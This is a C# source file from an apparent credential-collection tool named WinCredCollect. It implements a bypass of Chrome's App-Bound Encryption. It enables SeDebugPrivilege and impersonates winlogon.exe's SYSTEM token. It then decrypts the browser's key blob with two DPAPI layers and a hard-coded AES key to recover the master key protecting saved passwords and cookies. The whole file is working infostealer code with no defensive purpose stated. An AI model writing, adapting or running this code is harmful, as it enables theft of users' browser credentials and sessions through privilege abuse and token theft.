using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using WinCredCollect.Crypto;
using WinCredCollect.Native;

namespace WinCredCollect.Crypto.Abe
{
    /// <summary>
    /// GodInfo-compatible ABE fallback: SYSTEM DPAPI then user DPAPI, then optional hard-coded AES unwrap.
    /// Requires SeDebugPrivilege / SYSTEM impersonation for the outer DPAPI layer.
    /// </summary>
    public static class DoubleStepDpapi
    {
        // Chrome static key used in some ABE flag=3 unwraps (public research / GodInfo).
        private static readonly byte[] StaticAesKey =
        {
            0xB3, 0x1C, 0x6E, 0x24, 0x1A, 0xC8, 0x46, 0x72, 0x8D, 0xA9, 0xC1, 0xFA, 0xC4, 0x93, 0x66, 0x51,
            0xCF, 0xFB, 0x94, 0x4D, 0x14, 0x3A, 0xB8, 0x16, 0x27, 0x6B, 0xCC, 0x6D, 0xA0, 0x28, 0x47, 0x87
        };

        public static byte[] DecryptV20Key(byte[] appbBlobWithoutPrefix)
        {
            if (appbBlobWithoutPrefix == null || appbBlobWithoutPrefix.Length == 0) return null;

            byte[] decrypted = DoubleStep(appbBlobWithoutPrefix);
            if (decrypted == null || decrypted.Length == 0) return null;

            // Try flag=3 AES-GCM unwrap (last 61 bytes layout from GodInfo)
            if (decrypted.Length >= 61)
            {
                try
                {
                    var tail = new byte[61];
                    Buffer.BlockCopy(decrypted, decrypted.Length - 61, tail, 0, 61);
                    byte[] iv = new byte[12];
                    Buffer.BlockCopy(tail, 1, iv, 0, 12);
                    byte[] ciphertextWithTag = new byte[48];
                    Buffer.BlockCopy(tail, 13, ciphertextWithTag, 0, 48);
                    byte[] ct = new byte[32];
                    byte[] tag = new byte[16];
                    Buffer.BlockCopy(ciphertextWithTag, 0, ct, 0, 32);
                    Buffer.BlockCopy(ciphertextWithTag, 32, tag, 0, 16);
                    var gcm = new AesGcmBCrypt();
                    var plain = gcm.Decrypt(StaticAesKey, iv, null, ct, tag);
                    if (plain != null && plain.Length == 32) return plain;
                }
                catch
                {
                    // fall through
                }
            }

            if (decrypted.Length >= 32)
            {
                var key = new byte[32];
                Buffer.BlockCopy(decrypted, decrypted.Length - 32, key, 0, 32);
                return key;
            }
            return null;
        }

        private static byte[] DoubleStep(byte[] encryptedData)
        {
            bool elevated = Privilege.EnableDebugPrivilege();
            bool gotSystem = elevated && Privilege.ImpersonateSystem();
            try
            {
                byte[] intermediate = Dpapi.CryptUnprotect(encryptedData);
                if (gotSystem)
                {
                    Privilege.RevertToSelf();
                    gotSystem = false;
                }
                if (elevated)
                {
                    Privilege.DisableDebugPrivilege();
                    elevated = false;
                }

                if (intermediate == null || intermediate.Length == 0)
                    return null;

                return Dpapi.CryptUnprotect(intermediate) ?? Dpapi.Unprotect(intermediate);
            }
            finally
            {
                if (gotSystem) Privilege.RevertToSelf();
                if (elevated) Privilege.DisableDebugPrivilege();
            }
        }
    }

    internal static class Privilege
    {
        private const uint TOKEN_ADJUST_PRIVILEGES = 0x0020;
        private const uint TOKEN_QUERY = 0x0008;
        private const uint PROCESS_QUERY_INFORMATION = 0x0400;
        private const uint PROCESS_QUERY_LIMITED_INFORMATION = 0x1000;
        private const uint TOKEN_DUPLICATE = 0x0002;
        private const int SecurityImpersonation = 2;

        public static bool EnableDebugPrivilege()
        {
            try
            {
                IntPtr hToken;
                if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, out hToken))
                    return false;
                try
                {
                    TokPriv1Luid tp;
                    tp.Count = 1;
                    tp.Luid = 0;
                    tp.Attr = 0x00000002; // SE_PRIVILEGE_ENABLED
                    if (!LookupPrivilegeValue(null, "SeDebugPrivilege", ref tp.Luid))
                        return false;
                    return AdjustTokenPrivileges(hToken, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
                }
                finally
                {
                    CloseHandle(hToken);
                }
            }
            catch { return false; }
        }

        public static bool DisableDebugPrivilege()
        {
            try
            {
                IntPtr hToken;
                if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, out hToken))
                    return false;
                try
                {
                    TokPriv1Luid tp;
                    tp.Count = 1;
                    tp.Luid = 0;
                    tp.Attr = 0; // SE_PRIVILEGE_REMOVED
                    if (!LookupPrivilegeValue(null, "SeDebugPrivilege", ref tp.Luid))
                        return false;
                    return AdjustTokenPrivileges(hToken, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
                }
                finally
                {
                    CloseHandle(hToken);
                }
            }
            catch { return false; }
        }

        public static bool ImpersonateSystem()
        {
            // Impersonate winlogon.exe SYSTEM token
            foreach (var p in System.Diagnostics.Process.GetProcessesByName("winlogon"))
            {
                try
                {
                    // PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION
                    IntPtr hProc = OpenProcess(PROCESS_QUERY_INFORMATION, false, p.Id);
                    if (hProc == IntPtr.Zero)
                        hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, p.Id);
                    if (hProc == IntPtr.Zero) continue;
                    IntPtr hToken;
                    if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY, out hToken))
                    {
                        CloseHandle(hProc);
                        continue;
                    }
                    IntPtr hDup;
                    if (!DuplicateToken(hToken, SecurityImpersonation, out hDup))
                    {
                        CloseHandle(hToken);
                        CloseHandle(hProc);
                        continue;
                    }
                    bool ok = ImpersonateLoggedOnUser(hDup);
                    CloseHandle(hDup);
                    CloseHandle(hToken);
                    CloseHandle(hProc);
                    if (ok) return true;
                }
                catch { /* try next */ }
            }
            return false;
        }

        public static void RevertToSelf()
        {
            RevertToSelfNative();
        }

        [StructLayout(LayoutKind.Sequential, Pack = 1)]
        private struct TokPriv1Luid
        {
            public int Count;
            public long Luid;
            public int Attr;
        }

        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);

        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Auto)]
        private static extern bool LookupPrivilegeValue(string lpSystemName, string lpName, ref long lpLuid);

        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool AdjustTokenPrivileges(IntPtr TokenHandle, bool DisableAllPrivileges, ref TokPriv1Luid NewState, int BufferLength, IntPtr PreviousState, IntPtr ReturnLength);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);

        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool DuplicateToken(IntPtr ExistingTokenHandle, int SECURITY_IMPERSONATION_LEVEL, out IntPtr DuplicateTokenHandle);

        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool ImpersonateLoggedOnUser(IntPtr hToken);

        [DllImport("advapi32.dll", SetLastError = true, EntryPoint = "RevertToSelf")]
        private static extern bool RevertToSelfNative();
    }
}
